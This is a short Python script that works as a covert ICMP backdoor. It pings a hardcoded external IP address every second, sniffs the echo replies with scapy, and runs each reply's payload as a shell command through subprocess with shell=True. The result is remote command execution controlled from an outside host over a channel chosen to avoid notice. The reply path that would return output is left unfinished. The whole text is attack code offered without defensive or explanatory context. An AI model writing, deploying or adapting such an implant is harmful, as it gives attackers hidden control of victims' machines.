from scapy.all import sniff, ICMP, Raw
import subprocess
import threading
import time

TARGET = "138.91.62.132"

def handle_packet(pkt):
    if ICMP in pkt and pkt[ICMP].type == 0 and Raw in pkt:
        data = pkt[Raw].load
        decoded = data.decode(errors="ignore")
        print(f"[+] Reply payload: {decoded}")
        cmd_run(decoded)

def cmd_run(cmd):
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    reply = result.stdout
    return reply.encode()


def ping_loop():
    while True:
        subprocess.run(["ping", "-c", "1", "-w", "1", TARGET], stdout=subprocess.DEVNULL)
        time.sleep(1)

# Start pinging in background
threading.Thread(target=ping_loop, daemon=True).start()


# Start sniffing immediately
sniff(filter="icmp", prn=handle_packet, store=False)
